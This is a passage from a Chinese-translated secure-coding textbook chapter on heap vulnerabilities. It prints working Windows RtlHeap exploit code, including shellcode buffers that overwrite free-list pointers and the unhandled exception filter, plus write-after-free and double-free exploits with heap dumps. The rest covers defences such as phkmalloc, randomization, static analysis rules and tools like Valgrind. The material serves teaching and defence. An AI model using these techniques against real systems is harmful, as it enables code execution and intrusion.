单击此处查看代码图像

```
01 int mem(char *buf) {
02   HLOCAL h1 = 0, h2 = 0;
03   HANDLE hp;
04
05   hp = HeapCreate(0, 0x1000, 0x10000);
06   if (!hp) return -1;
07   h1 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 260);
08   strcpy((char *)h1, buf);
09   h2 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 260);
10   puts("we never get here");
11   return 0;
12 }
13
14 int main(void) {
15   HMODULE l;
16   l = LoadLibrary("wmvcore.dll");
17   MakeMalArg();
18   mem(buf);
19   return 0;
20 }
```

图 4.20 显示了第 7 行调用 HeapAlloc() 后堆的组织方式。h1 变量指向 0x00ba0688，即用户内存的起始位置。在此示例中，实际用户空间填充了 0x61 以将其与其他内存区分开来。由于 260 字节的分配不是 8 的倍数，内存管理器额外分配了 4 字节内存。这些字节在图中仍具有值 0x00。在这些字节之后是一个大小为 2,160 字节（0x10e x 8）的大空闲块的起始位置。在 8 字节边界标记之后是指向 FreeList[0] 的前向指针（flink）和后向指针（blink），地址分别为 0x00ba0798 和 0x00ba079c。这些指针可以通过第 8 行的 strcpy() 调用被覆写，以将控制权转移到用户提供的 shellcode。

示例 4.20 包含可用于为攻击 mem() 函数中的漏洞创建恶意参数的代码。第 10 行和第 11 行的 strcat() 调用覆写了尾随空闲块中的前向和后向指针。前向指针被替换为将转移控制权的地址。后向指针被替换为要被覆写的地址。

![](img/306ff08bf9633cc820247ee762b7c9da_133_0.png)

图 4.20. 第一个 HeapAlloc() 之后的堆组织

## 示例 4.20. 缓冲区溢出的 Shellcode 准备

单击此处查看代码图像

```
01 char buffer[1000] = "";
02 void buildMalArg() {
03 int addr = 0, i = 0;
04 unsigned int systemAddr = 0;
05 char tmp[8];
06 systemAddr = GetAddress("msvcrt.dll", "system");
07 for (i=0; i < 66; i++) strcat (buffer, "DDDD");
08 strcat (buffer, "\xeb\x14");
09 strcat (buffer, "\x44\x44\x44\x44\x44\x44\x44\x44");
10 strcat (buffer, "\x73\xf6\x86\x68\x08");
11 strcat (buffer, "\x4c\x04\x5d\x5d\x7c");
12 for (i = 0; i < 21; i++) strcat (buffer, "\x90");
13 strcat (buffer,
14 "\x33\xc0\x50\x68\x63\x61\x6c\x63\x68\x54\x55\x50\x50\x53\x8B\x9");
15 fixupaddresses (tmp, systemAddr);
16 strcat (buffer, tmp);
17 strcat (buffer,"\xff\xd1\x90\x90\x90");
18 return;
19 }
```

与覆写栈上的返回地址不同，攻击者可以覆写异常处理程序的地址。这几乎可以保证下次访问堆时会发生异常，因为溢出正在覆写堆中的控制结构。

攻击者可以覆写放置在函数栈帧中的函数级异常处理程序指针，如第 3 章所示。如果未指定处理程序，异常将由每个线程和进程的顶级异常处理程序处理。此异常处理程序可以通过应用程序使用 SetUnhandledExceptionFilter() 函数来替换。以下代码显示了此函数的反汇编：

```
1 [ SetUnhandledExceptionFilter(myTopLevelFilter); ]
2 mov ecx, dword ptr [esp+4]
3 mov eax, dword ptr ds:[7C5D044Ch]
4 mov dword ptr ds:[7C5D044Ch], ecx
5 ret 4
```

该函数只是用用户提供的过滤器地址替换现有未处理异常过滤器的地址。从检查反汇编中可以明显看出，此过滤器的位置是 0x7C5D044C。⁸ 此值（小端格式为 \x4c\x04\x5d\x5d\x7c）附加到示例 4.20 第 13 行的恶意参数中。由于缓冲区溢出，此地址覆写了尾随空闲块中的后向指针。缓冲区溢出发生并触发异常后，控制权将转移到用户提供的地址，而不是未处理异常过滤器。

8 未处理异常过滤器的位置在不同 Windows 版本中有所不同。例如，对于 Windows XP Service Pack 1，未处理异常过滤器存储在 0x77ed73d4。但是，在 Visual C++ 调试器中查看 SetUnhandledExceptionFilter() 函数的反汇编是确定未处理异常过滤器地址的一种简单可靠的方法。

通常，用于覆写前向指针的地址是 shellcode 的地址。由于 RtlHeap 随后会覆写 shellcode 的前 4 字节，攻击者可能更倾向于使用跳板间接将控制权转移到 shellcode。

跳板允许攻击者在事先不知道 shellcode 绝对地址的情况下将控制权转移到 shellcode。如果程序寄存器包含相对于 shellcode 地址的值，可以先将控制权转移到一组指令，该指令间接通过寄存器转移控制权，从而将控制权转移到 shellcode。这一组指令——即跳板——位于已知或可预测的地址，为将控制权转移到 shellcode 提供了可靠的机制。

调用时，未处理异常过滤器会收到一个指向 EXCEPTION_POINTERS 结构的指针。调用时，esi 寄存器包含此结构的地址。从 esi 值开始偏移 76（0x4c）字节处有一个地址，该地址指回 shellcode 缓冲区，从而提供跳板。执行指令 call dword ptr[esi+0x4c] 将控制权转移到 shellcode。

跳板可以通过检查程序映像或动态链接库来静态定位，也可以通过加载库并在内存中搜索来动态定位。这两种方法都需要了解可移植可执行（PE）文件格式。⁹

2 Microsoft 将 PE 文件格式作为原始 Win32 规范的一部分引入。但是，PE 文件源自早期在 VAX/VMS 上发现的通用对象文件格式（COFF）。这很合理，因为原始 Windows NT 团队的大部分成员来自数字设备公司。

## 写入已释放内存

使用 RtlHeap 的应用程序也容易受到写入已释放内存导致的漏洞影响。示例 4.21 显示了一个包含写入已释放内存缺陷的简单程序。在此示例中，第 10 行创建了一个堆，第 11 行分配了一个由 h1 表示的 32 字节块，并在第 12 行“错误地”释放了它。然后在第 13 行和第 14 行将用户提供的数据写入已释放的块中。

## 示例 4.21. RtlHeap 写入已释放内存

单击此处查看代码图像

```
01 typedef struct _unalloc {
02   PVOID fp;
03   PVOID bp;
04 } unalloc, *Punalloc;
05
06 char shellcode[] = "\x90\x90\x90\x90\xb0\x06\x90\x90";
07 int main(int argc, char * argv[]) {
08   HLOCAL h1;
09   HLOCAL h2;
10   HANDLE hp;
11   hp = HeapCreate(0, 0x1000, 0x10000);
12   h1 = (Punalloc)HeapAlloc(hp, HEAP_ZERO_MEMORY, 32);
13   HeapFree(hp, 0, h1);
14   h1->fp = (PVOID) (0x042B17C - 4);
15   h1->bp = shellcode;
16   h2 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 32);
17   HeapFree(hp, 0, h2);
18   return 0;
19 }
```

释放 h1 时，它被放置在 32 字节空闲块列表上。在空闲列表上时，块的第一个双字可用内存保存指向列表中下一个块的前向指针，第二个双字保存后向指针。在此示例中，只有一个空闲块，因此前向和后向指针都引用列表的头部。在我们的示例中，前向指针被替换为要覆写的地址减去 4 字节。后向指针被覆写为 shellcode 的地址。

现在可以诱导 HeapAlloc() 将第二个双字写入由第一个双字指定的地址，方法是请求与被操纵块大小相同的块。第 15 行的 HeapAlloc() 调用会将 HeapFree() 的地址覆写为我们 shellcode 的地址，因此当在第 16 行调用 HeapFree() 时，控制权将转移到 shellcode。

## 双重释放

Microsoft 在 Internet Explorer（MS04-025/VU#685364）以及 Windows XP、Windows Server 2003、Windows NT 4.0、Windows 2000 和 Windows 98、98 SE、ME 中的 Microsoft Windows ASN.1 库中宣布了关键的双重释放漏洞（MS04-011/VU#255924）。

示例 4.22 显示了一个包含双重释放漏洞及其针对 Windows 2000 的漏洞利用的程序。为提高可读性，已移除输出调用。

易受攻击的程序在第 7 行至第 16 行分配了五个大小各异的内存块，并将其存储在变量 h1、h2、h3、h4 和 h5 中。程序随后在第 17 行释放 h2，在第 18 行释放 h3，然后在第 19 行尝试第二次释放 h3。

## 示例 4.22. RtlHeap 双重释放漏洞

单击此处查看代码图像

```
01 char buffer[1000] = "";
02 int main(int argc, char * argv[]) {
03   HANDLE hp;
04   HLOCAL h1, h2, h3, h4, h5, h6, h7, h8, h9;
05

06   hp = HeapCreate(0, 0x1000, 0x10000);
07   h1 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 16);
08   memset(h1, 'a', 16);
09   h2 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 16);
10   memset(h2, 'b', 16);
11   h3 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 32);
12   memset(h3, 'c', 32);
```





```c
13 h4 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 16);
14 memset(h4, 'd', 16);
15 h5 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 8);
16 memset(h5, 'e', 8);
17 HeapFree(hp, 0, h2);
18 HeapFree(hp, 0, h3);
19 HeapFree(hp, 0, h3);
20 h6 = HeapAlloc(hp, 0, 64);
21 memset(h6, 'f', 64);
22 strcpy((char *)h4, buffer);
23 h7 = HeapAlloc(hp, 0, 16);
24 puts("Never gets here.");
25 }
```

示例 4.23 显示了在示例 4.22 的第 17 行释放 h2 后的堆状态。10 输出的上半部分显示了空闲列表结构的状态。FreeList[0] 包含位于 0x0BA07078 的一个空闲块，以及位于 0x00BA06A0 的 FreeList[3] 上的第二个空闲块。这个空闲块 h2 位于 FreeList[3]，是因为该列表包含 24 字节的空闲块，而 h2 的长度为 24 字节，包括 16 字节的用户区和 8 字节的头部。10 有趣的是，此时再次释放 h2 会失败。

## 示例 4.23. 释放 h2 后的堆

![](img/306ff08bf9633cc820247ee762b7c9da_136_0.png)

```
freeing h2: 00BA06A0
List head for FreeList[0] 00BA0178->00BA0708
Forward links:
Chunk in FreeList[0] -> chunk: 00BA0178
Backward links:
Chunk in FreeList[0] -> chunk: 00BA0178
List head for FreeList[3] 00BA0190->00BA06A0
Forward links:
Chunk in FreeList[3] -> chunk: 00BA0190
Backward links:
Chunk in FreeList[3] -> chunk: 00BA0190

00BA0000:
0680 03 00 08 00 00 01 08 00 61 61 61 61 61 61 61 61 .......aaaaaaaa
0690 61 61 61 61 61 61 61 61 03 00 03 00 00 00 00 08 00 aaaaaaaa...
06a0 90 01 ba 00 90 01 ba 00 62 62 62 62 62 62 62 62 62 bbbbbbbbbb
06b0 05 00 03 00 00 01 08 00 63 63 63 63 63 63 63 63 63 cccccccccc
06c0 63 63 63 63 63 63 63 63 63 63 63 63 63 63 63 63 cccccccccccccc
06d0 63 63 63 63 63 63 63 03 00 05 00 00 00 01 08 00 cccccccccccccc
06e0 64 64 64 64 64 64 64 64 64 64 64 64 64 64 64 64 dddddddddddddddd
06f0 02 00 03 00 00 01 08 00 65 65 65 65 65 65 65 65 eeeeeeee
0700 20 01 02 00 00 10 00 78 01 ba 00 78 01 ba 00 ....X.x.x.x.
```

示例 4.23 的下半部分显示了内存内容，从 h1 开始前的 8 字节开始。每个内存块都可以清晰地识别，因为每个块都填充了英文字母表中的相应字母。8 字节的头部也可以清晰地看到。因为 h2 已经被释放，它已被添加到空闲列表中。h2 用户区的前 8 字节（从 0x00BA06A0 开始）已被指向列表头部的前向和后向指针覆盖。

示例 4.24 显示了在示例 4.22 的第 18 行首次释放 h3 后的堆。因为 h2 和 h3 相邻，这两个块被合并。这很明显，因为 FreeList[3] 上的空闲块已被 FreeList[8] 上的块替换，因为 h3 是 40 字节（包括 8 字节的头部），而最初分配给 h2 的空间是 24 字节，这意味着空闲合并块现在长度为 64 字节。因为 h3 已被合并，h3 用户区的前 8 字节中没有指针，但 h2 中的指针已更新为指向 FreeList[8]。

## 示例 4.24. 释放 h3 后的堆

![](img/306ff08bf9633cc820247ee762b7c9da_136_1.png)

```
freeing h3 (1st time): 00BA06B8
List head for FreeList[0] 00BA0178->00BA0708
Forward links:
Chunk in FreeList[0] -> chunk: 00BA0178
Backward links:
Chunk in FreeList[0] -> chunk: 00BA0178
List head for FreeList[8] 00BA01B8->00BA06A0
Forward links:
Chunk in FreeList[8] -> chunk: 00BA01B8
Backward links:
Chunk in FreeList[8] -> chunk: 00BA01B8

00BA0000:
0680 03 00 08 00 00 00 01 08 00 01 61 61 61 61 61 61 ........aaaaaaaa
0690 61 61 61 61 61 61 61 61 61 61 11 61 00 00 08 00 aaaaaaaa.........
06a0 b8 01 ba 00 b8 01 ba 00 62 62 62 62 62 62 62 62 ........bbbbbbbb
06b0 62 62 00 00 00 01 08 00 63 63 63 63 63 63 63 63 ........cccccccc
06c0 63 63 63 63 63 63 63 63 63 63 63 63 63 63 63 63 cccccccccccccccc
06d0 63 63 63 63 63 63 63 63 00 00 08 00 00 01 08 00 ccccccc.........
06e0 64 64 64 64 64 64 64 64 64 64 64 64 64 64 64 64 dddddddddddddddd
06f0 02 00 03 00 00 01 08 00 65 65 65 65 65 65 65 65 ........eeeeeeee
0700 20 01 02 00 00 10 00 00 78 01 ba 00 78 01 ba 00 .......x...X....
```

到目前为止，示例程序中的所有操作都是有效的。但是，示例 4.22 中对 h3 的第二次释放是一个编程错误和安全缺陷。示例 4.25 说明了在示例 4.22 的第 19 行第二次释放 h3 后堆会发生什么。经过检查，很明显堆已损坏。首先，空闲列表已完全消失。其次，FreeList[0] 现在指向 0x00BA06A0——h2 的原始位置。显然，RtlHeap 现在认为从 0x00BA06A0 开始的所有存储都属于一个单一的、大的 2,408 字节空闲块。但是，我们的两个已分配块 h4 和 h5 位于这个 supposedly 未分配区域的中间。

## 示例 4.25. h3 被双重释放后的堆

点击此处查看代码图像

```
freeing h3 (2nd time): 00BA06B8
List head for FreeList[0] 00BA0178->00BA06A0
Forward links:
Chunk in FreeList[0] -> chunk: 00BA0178
Backward links:
Chunk in FreeList[0] -> chunk: 00BA0178

00BA0000:
0680 03 00 08 00 00 00 01 08 00 01 61 61 61 61 61 61 ........aaaaaaaa
0690 61 61 61 61 61 61 61 61 61 61 11 61 00 00 08 00 aaaaaaaa.........
06a0 78 01 ba 00 78 01 ba 00 62 62 62 62 62 62 62 62 x...X...bbbbbbbb
06b0 62 62 00 00 00 01 08 00 63 63 63 63 63 63 63 63 ........cccccccc
06c0 63 63 63 63 63 63 63 63 63 63 63 63 63 63 63 63 cccccccccccccccc
06d0 63 63 63 63 63 63 63 63 00 00 08 00 00 01 08 00 ccccccc.........
06e0 64 64 64 64 64 64 64 64 64 64 64 64 64 64 64 64 dddddddddddddddd
06f0 02 00 03 00 00 01 08 00 65 65 65 65 65 65 65 65 ........eeeeeeee
0700 20 01 0d 00 00 10 00 00 78 01 ba 00 78 01 ba 00 .......x...X....
```

这种情况似乎非常适合被利用。我们知道，攻击者可以通过覆盖指向 FreeList[0] 的前向和后向指针，将控制权转移到任意地址。这些指针目前位于 0x00BA06A0，但 h2 已经被释放，因此没有指向该地址的有效指针。相反，利用程序分配了另外 64 字节，将 8 字节的头部以及前向和后向指针推送到 0x00ba06e0——即 h4 引用的内存块的位置。示例 4.22 的第 22 行包含一个向 h4 进行 strcpy() 的操作，它会覆盖前向和后向指针，而不会写出内存块的边界。

## 查找旁路表

本节中的利用程序专注于操纵空闲列表数据管理，但利用程序也有可能操纵 RtlHeap 中的查找旁路列表管理算法。例如，如果缓冲区溢出到驻留在查找旁路列表中的空闲内存块，则攻击者可以将 flink 指针替换为任意值。

如果此块被重新分配，替换后的 flink 指针会被复制到查找旁路列表的头部。下次从此列表分配块时，HeapAlloc() 函数将返回此攻击者提供的值。

### 4.8. 缓解策略

导致基于堆的漏洞的内存管理缺陷尤其棘手，因为这些缺陷对程序执行可能没有明显影响，因此可能不被发现。可以使用多种缓解策略来消除或减少基于堆的漏洞。许多用于防止基于栈的溢出的策略也可用于缓解基于堆的漏洞。

### 空指针

减少 C 和 C++ 程序中漏洞的一种明显技术是在引用的内存被释放后将指针设置为 `NULL`。悬空指针（指向已释放内存的指针）可能导致向已释放内存写入以及双重释放漏洞。任何尝试解引用指针的行为都会导致故障，这增加了在实现和测试期间检测到错误的可能性。此外，如果将指针设置为 `NULL`，则可以多次释放内存而不会产生后果。

虽然将指针设置为 `NULL` 应该能显著减少因向已释放内存写入和双重释放漏洞而导致的漏洞，但当多个指针都引用同一数据结构时，它无法防止这些漏洞。

在带有垃圾回收器的系统中，当不再需要指定数据时，应将所有指针或引用设置为 `NULL`。否则，数据不会被垃圾回收。没有垃圾回收器的系统应在删除指向数据的最后一个指针或引用之前释放该数据。

### 一致的内存管理约定

防止内存管理问题的最有效方法是在编写内存管理代码时保持纪律。开发团队应采用标准方法并始终如一地应用。一些良好实践包括：

- 为分配和释放内存使用相同的模式。在 C++ 中，在构造函数中执行所有内存分配，在析构函数中执行所有内存释放。在 C 中，定义执行等效功能的 `create()` 和 `destroy()` 函数。
- 在同一模块、同一抽象级别分配和释放内存。在子例程中释放内存会导致关于何时、何地以及是否释放内存的混淆。
- 匹配分配和释放。如果有多个构造函数，请确保析构函数可以处理所有可能性。

坚定的一致性通常是避免内存管理错误的最佳方法。MIT krb5 Security Advisory 2004-002[1] 提供了一个很好的示例，说明不一致的内存管理实践如何导致软件漏洞。[1] 参见 http://web.mit.edu/kerberos/advisories/MITKRB5-SA-2004-002-dbfree.txt

在 MIT krb5 库中，在所有直到并包括 krb5-1.3.4 的版本中，ASN.1 解码器函数及其调用者不使用一致的内存管理约定。调用者期望解码器分配内存。调用者通常具有错误处理代码，如果指向分配内存的指针非空，则释放由 ASN.1 解码器分配的内存。在遇到错误条件时，ASN.1 解码器本身会释放它们分配的内存，但不会将相应的指针设置为 `NULL`。当某些库函数从 ASN.1 解码器接收到错误时，它们尝试将非空指针（指向已释放内存）传递给 `free()`，从而导致双重释放。

此示例还表明将悬空指针设置为 `NULL` 的价值。

### phkmalloc

phkmalloc 由 Poul-Henning Kamp 为 FreeBSD 在 1995-96 年编写，随后被多个操作系统改编，包括 NetBSD、OpenBSD 和多个 Linux 发行版。

phkmalloc 旨在在虚拟内存系统中高效运行，这作为副作用产生了更强的检查。更强的检查导致发现了一些应用程序中的内存管理错误，并产生了使用 phkmalloc 来暴露和防止 malloc-API 错误和误用的想法 [Kamp 1998]。这种方法之所以可能，是因为 phkmalloc 固有地不信任程序员。phkmalloc 可以在不解引用的情况下确定传递给 `free()` 或 `realloc()` 的指针是否有效。phkmalloc 无法检测是否传递了错误（但有效）的指针，但可以检测所有未由内存分配函数返回的指针。因为 phkmalloc 可以确定指针是已分配还是已释放，所以它检测所有双重释放错误。对于非特权进程，这些错误被视为警告，这意味着进程可以在不危及内存管理数据结构的情况下生存。但是，启用 A 或 abort 选项会导致这些警告被视为错误。错误是终止性的，并导致调用 `abort()`。表 4.2 显示了 phkmalloc 的一些具有安全影响的可配置选项。

## 表 4.2. phkmalloc 的安全影响





| 标志 | 描述 |
|---|---|
| A | 中止。内存分配函数将终止进程，而不是容忍失败。核心文件将表示失败的时间，而不是访问空指针的时间。 |
| X | 对于任何分配函数，不返回错误，而是在 stderr 上显示诊断消息并调用 abort()。 |
| J | 垃圾。在分配的区域中填充一些垃圾数据。目前，垃圾数据是 0xd0 字节。 |
| Z | 零。在分配的区域中填充一些垃圾数据（参见 J），但用户请求的确切长度除外，该长度将被清零。 |

在并发版本系统（CVS）双重释放漏洞（参见“CVS 服务器双重释放”）之后，A 选项已成为敏感进程（这些进程有些任意地定义为 setuid、setgid、root 或 wheel 进程）的自动和强制选项：

```
if (malloc_abort || issetugid() ||
    getuid() == 0 || getgid() == 0)
```

有关 CVS 服务器漏洞及其对 phkmalloc 安全影响的更完整描述记录在“BSD 堆粉碎”[Smashing 2005]中。

由于指针检查的成功，添加了 J（垃圾）和 Z（零）选项以发现更多内存管理缺陷。J 选项用值 0xd0 填充分配的区域，因为当 4 个这样的字节转换为指针（0xd0d0d0d0）时，它引用内核的受保护内存，因此进程将异常终止。Z 选项也用垃圾数据填充内存，但用户请求的确切长度除外，该长度将被清零。FreeBSD 版本的 phkmalloc 还可以使用带有 U 选项的 ktrace() 功能提供所有内存分配和释放请求的跟踪。

phkmalloc 已用于在 fsck、ypserv、cvs、mountd、inetd 和其他程序中发现内存管理缺陷。phkmalloc 通过在以下位置扫描标志来确定设置了哪些选项：

- 1. 符号链接 /etc/malloc.conf
- 2. 环境变量 MALLOC_OPTIONS
- 3. 全局变量 malloc_options

标志是单个字母；大写表示开启，小写表示关闭。

## 随机化

随机化基于这样一个原理：击中移动目标比击中静止目标更困难。malloc() 分配的内存地址相当可预测。随机化内存管理器返回的内存块地址，可以使利用基于堆的漏洞更加困难。

随机化内存地址可以在多个位置发生。对于 Windows 和 UNIX 操作系统，内存管理器从操作系统请求内存页，然后将其分解为小块，并按应用程序进程的要求进行管理。可以随机化操作系统返回的页和内存管理器返回的块地址。

例如，OpenBSD 内核使用 mmap() 分配或映射其他内存页。只要未指定 MAP_FIXED 标志，mmap() 函数在每次执行分配时都会返回一个随机地址。malloc() 函数也可以配置为返回随机块。结果是，每次运行程序时，它都会表现出不同的地址空间行为，使攻击者更难猜测必须覆盖以利用漏洞的内存结构位置。由于随机化可能使调试变得困难，因此通常可以在运行时启用或禁用它。此外，随机化会增加不可预测但通常显著的性能开销。

## OpenBSD

OpenBSD UNIX 变体在设计时更加强调安全性。OpenBSD 采用了 phkmalloc 并对其进行了调整，以支持随机化和保护页——即放置在所有大小为一个页或更大的内存分配之间的未映射页，用于检测溢出。表 4.3 显示了为 OpenBSD 版本的 phkmalloc 添加的一些其他安全选项。默认选项为 AJ。

### 表 4.3. OpenBSD phkmalloc 的安全选项

| 标志 | 描述 |
|---|---|
| F | 释放保护。启用释放后使用保护。空闲列表上的未使用页受到读写保护，以在访问时导致段错误。 |
| G | 保护。启用保护页和块随机化。每个页大小或更大的分配后面都跟随一个保护页，任何访问都会导致段错误。小于页大小的块以随机顺序返回。 |

## jemalloc 内存管理器

jemalloc 内存管理器由 Jason Evans 为 FreeBSD 编写，因为 libc 需要一个高性能、支持对称多处理（SMP）的内存分配器。jemalloc 内存管理器在 phkmalloc 的基础上设计，更加强调可扩展性和碎片化行为。jemalloc 已集成到 FreeBSD，并支持与 phkmalloc 相同的许多安全功能。其性能随线程数量增加到处理器数量为止进行扩展。此后，性能保持不变 [Evans 2006]。

为了处理多线程同步，jemalloc 将堆划分为称为竞技场的多个子堆。通过使用四倍于处理器数量的竞技场，可以降低对任何单个竞技场并发访问的概率，从而有助于可扩展性。

有多种版本的 jemalloc 可用，从适用于 FreeBSD、Linux、Windows 和 Mac OS 的标准分发版，到 Mozilla Firefox 和 NetBSD 的默认内存管理器。

jemalloc 内存管理器不实现取消链接或前向链接，这些技术已被证明对利用 dlmalloc 和 Microsoft Windows 分配器起到了催化作用。已演示的攻击则侧重于如何强制内存分配函数返回一个可能指向已初始化内存区域的块，希望该区域可能包含对目标应用程序功能至关重要的对象，例如虚拟指针（VPTRs）、函数指针和缓冲区大小 [huku 2012]。考虑到现代操作系统中存在的各种反利用机制（例如，地址空间布局随机化 [ASLR] 和数据执行防护 [DEP]），这种结果对攻击者来说可能比任意内存写入更有用 [argp 2012]。

## 静态分析

ISO/IEC TS 17961 [Seacord 2012a] 定义了 C 语言安全编码规则，要求分析引擎诊断这些规则的违规行为，以符合此规范。这些规则为任何符合规范的静态分析实现的客户提供最小覆盖保证，并正在被众多分析器供应商采用。

ISO/IEC TS 17961 包含若干旨在使用标准 C 库函数检测安全缺陷的规则，包括以下规则：

- [accfree] 访问已释放内存：在由内存管理函数释放已分配的动态存储块后，应诊断对已释放内存中任何指针的求值，包括解引用、作为算术运算操作数、类型转换或赋值右侧。

- [nullref] 解引用越界指针：应诊断对受污染或越界指针的解引用。

- [fileclose] 未在不再需要时关闭文件或释放动态内存：在存储调用返回值的最后一个指针对象的生命周期结束后，如果未使用该指针值调用标准内存释放函数，则应诊断对标准内存分配函数的调用。

- [liberr] 未检测和处理标准库错误：未在检测到或不存在标准库错误条件时有条件地分支，应予以诊断。表 4.4 列出了标准 C 内存分配函数及其在成功和错误时的返回值。

### 表 4.4. 库函数和返回值

| 函数 | 成功返回 | 错误返回 |
|---|---|---|
| aligned_alloc | 指向空间的指针 | NULL |
| calloc | 指向空间的指针 | NULL |
| malloc | 指向空间的指针 | NULL |
| realloc | 指向空间的指针 | NULL |

- [libptr] 通过库函数形成无效指针：当标准内存分配函数的调用出现在以下任何上下文中时，推定其意图用于类型 T *：

  - 作为类型 T * 对象赋值的右操作数
  - 作为类型 T * 对象的初始化器
  - 作为传递为类型 T * 参数的表达式
  - 作为返回类型 T * 函数的 return 语句中的表达式

当标准内存分配函数接受大小整数参数 n 并推定意图用于类型 T * 时，如果 n < sizeof(T)，则应予以诊断。

- [dblfree] 多次释放内存：应诊断多次释放内存的行为。

- [uninitref] 引用未初始化内存：应诊断通过非 unsigned char 类型的左值访问未初始化内存的行为。

在可行的最大范围内，静态分析应针对可强制执行的规则既健全又完整。如果分析器没有给出假阴性结果（即能够在整个程序中找到规则的所有违规行为），则该分析器被认为是健全的（针对特定规则）。如果分析器不发出假阳性结果或误报，则该分析器被认为是完整的。对于需要最少人工输入并可扩展到大型代码库的自动化工具，假阴性和假阳性之间经常存在权衡。

## 运行时分析工具

能够检测内存违规的运行时分析工具对于消除可能导致基于堆的漏洞的内存相关缺陷非常有帮助。这些工具通常具有较高的运行时开销，阻止其在已部署的系统中使用。相反，这些工具通常在测试期间使用。要有效，这些工具必须与评估失败模式和已处理用户场景的测试套件一起使用。

## 纯净性

Purify 和 PurifyPlus 是 IBM（原 Rational）的运行时分析工具。Purify 执行内存损坏和内存泄漏检测功能，适用于 Windows 和 Linux 平台 [IBM 2012a]。它在运行时检测程序何时读取或写入已释放内存，或释放非堆或未分配内存，并识别超出数组边界的写入。它根据哪些读取、写入和释放操作是合法的，以颜色标记内存状态，如图 4.21 所示。





![](img/306ff08bf9633cc820247ee762b7c9da_142_0.png)

## 图 4.21. 内存访问错误检查（来源：[Rational 2003]）

PurifyPlus 除了具备 Purify 的功能外，还包括两项功能。PurifyPlus 执行代码覆盖率和性能分析，并且同时适用于 Windows 和 Linux。它能识别未经测试的代码行，并找出应用程序性能瓶颈。

## Valgrind

Valgrind 允许您分析和调试 Linux/x86-32 可执行文件 [Valgrind 2004]。该系统由软件中的合成 x86-32 CPU 和一组调试、分析及其他工具组成。该架构是模块化的，因此可以轻松创建新工具，而不会干扰现有结构。Valgrind 与 CPU、操作系统以及（在较小程度上）编译器和基本 C 库的细节紧密相关。Valgrind 可在多个 Linux 平台上使用，并根据 GNU 通用公共许可证第 2 版授权。

Valgrind 包含内存检查工具 Memcheck，用于检测常见的内存错误。此类错误包括访问无效内存、使用未初始化的值、错误释放内存以及内存泄漏。但是，Memcheck 不检查静态数组的边界。

在以下代码中，如果输入过长的字符串，Valgrind 将检测到缓冲区溢出：

单击此处查看代码图像

```
1 /* caesar.c */
2 #define LINELENGTH 80
3 /* ... */
4 if ((inbuf = malloc(LINELENGTH)) )
5 errx(1, "Couldn't allocate memory. ");
6 while (fgets(inbuf, 100, infile)
```

发生溢出时，Valgrind 会生成类似于以下的消息，指出 80 字节内存块之后写入了字节。

单击此处查看代码图像

```
[...lots of invalid read/write messages...]
==22501== Invalid write of size 1
==22501== at 0x401E842: memcpy(mc_replace_strmem.c:406)
==22501== by 0x4085102: _IO_getline_info(in /lib/tls/...
==22501== by 0x4084F8E: _IO_getline(in /lib/tls/...
==22501== by 0x4083F1B: fgets(in /lib/tls/i686/libc/libc-2.3.6.so)
==22501== by 0x8048873: main (caesar.c:43)
==22501== Address 0x401603A7 is 15 bytes after block of size 80 alloc'd
==22501== at 0x401C621: malloc (vg_replace_malloc.c:149)
==22501== by 0x80487CA: main (caesar.c:43)
[...]
==22501== ERROR SUMMARY: 52 errors from 7 contexts
==22501== malloc/free: in use at exit: 2,032 bytes in 27 blocks.
==22501== malloc/free: 27 allocs, 0 frees, 2,032 bytes allocated.
```

Valgrind 还检测以下程序片段中未初始化值的使用：

单击此处查看代码图像

```
1 /* in decrypt() of caesar.c */
2 int i;
/* ... */
4 if ((rot < 0) || (rot > 26))
5     errx(i, "bad rotation value");
```

在这种情况下，Valgrind 生成一条消息，指出 i 的值未初始化：

单击此处查看代码图像

```
==20338== SyscallParamExecve_group contains uninitialized byte(s)
==20338==    at 0x40BC4F4: _Exit (in /lib/tls/i686/cmov/libc-2.3.6.so)
==20338==    by 0x40B80924: execv (in /lib/tls/i686/cmov/libc-2.3.6.so)
==20338==    by 0x80488C8: decrypt (caesar.c:62)
==20338==    by 0x8048848: main (caesar.c:51)
==20338==
==20338== ERROR SUMMARY: 1 errors from 1 contexts
```

Valgrind 还有助于检测内存泄漏的存在。例如，以下报告显示分析的程序包含多个内存泄漏。内存泄漏可能允许攻击者对受影响的程序造成拒绝服务。

单击此处查看代码图像

```
==6436== 1,300 bytes in 13 blocks are lost in loss record 4 of 4
==6436==    at 0x4022A88: malloc (vg_replace_malloc.c:207)
==6436==    by 0x80488FB: decrypt (caesar.c:64)
==6436==    by 0x8048863: main (caesar.c:51)
==6436==
==6436== LEAK SUMMARY:
==6436==    definitely lost: 1,432 bytes in 27 blocks.
==6436==      possibly lost: 0 bytes in 0 blocks.
==6436==    still reachable: 704 bytes in 2 blocks.
==6436==         suppressed: 0 bytes in 0 blocks.
```

## Insure++

Parasoft Insure++ 是一种自动化运行时应用程序测试工具，可检测内存损坏、内存泄漏、内存分配错误、变量初始化错误、变量定义冲突、指针错误、库错误、I/O 错误和逻辑错误 [Parasoft 2004]。

在编译期间，Insure++ 读取并分析源代码，在每一行周围插入测试和分析函数。Insure++ 构建所有程序元素的数据库。特别是，Insure++ 检查以下类别的动态内存问题：

- 从已释放内存中读取或向其写入
- 将悬空指针作为参数传递给函数或从函数返回它们
- 多次释放同一内存块
- 尝试释放静态分配的内存
- 释放栈内存（局部变量）
- 传递一个指向 `free()` 但不指向内存块开头的指针
- 使用 `NULL` 或未初始化指针调用 `free`
- 将错误数据类型的参数传递给 `malloc()`、`calloc()`、`realloc()` 或 `free()`

## Application Verifier

Microsoft 的 Application Verifier 帮助您发现 Windows 平台应用程序代码中常见的兼容性问题。

Page Heap 实用程序（以前曾随 Windows 应用程序兼容性工具包分发）已集成到 Application Verifier 的 Detect Heap Corruptions 测试中。它侧重于损坏而非泄漏，并能发现几乎任何可检测的堆相关错误。

Application Verifier 页堆测试的一个优点是，许多错误可以在发生时即被检测到。例如，动态分配缓冲区末尾的 off-by-one 字节错误可能会导致立即发生访问违例。对于无法即时检测的错误类别，错误报告会延迟，直到块被释放为止。

### 4.9. 著名漏洞

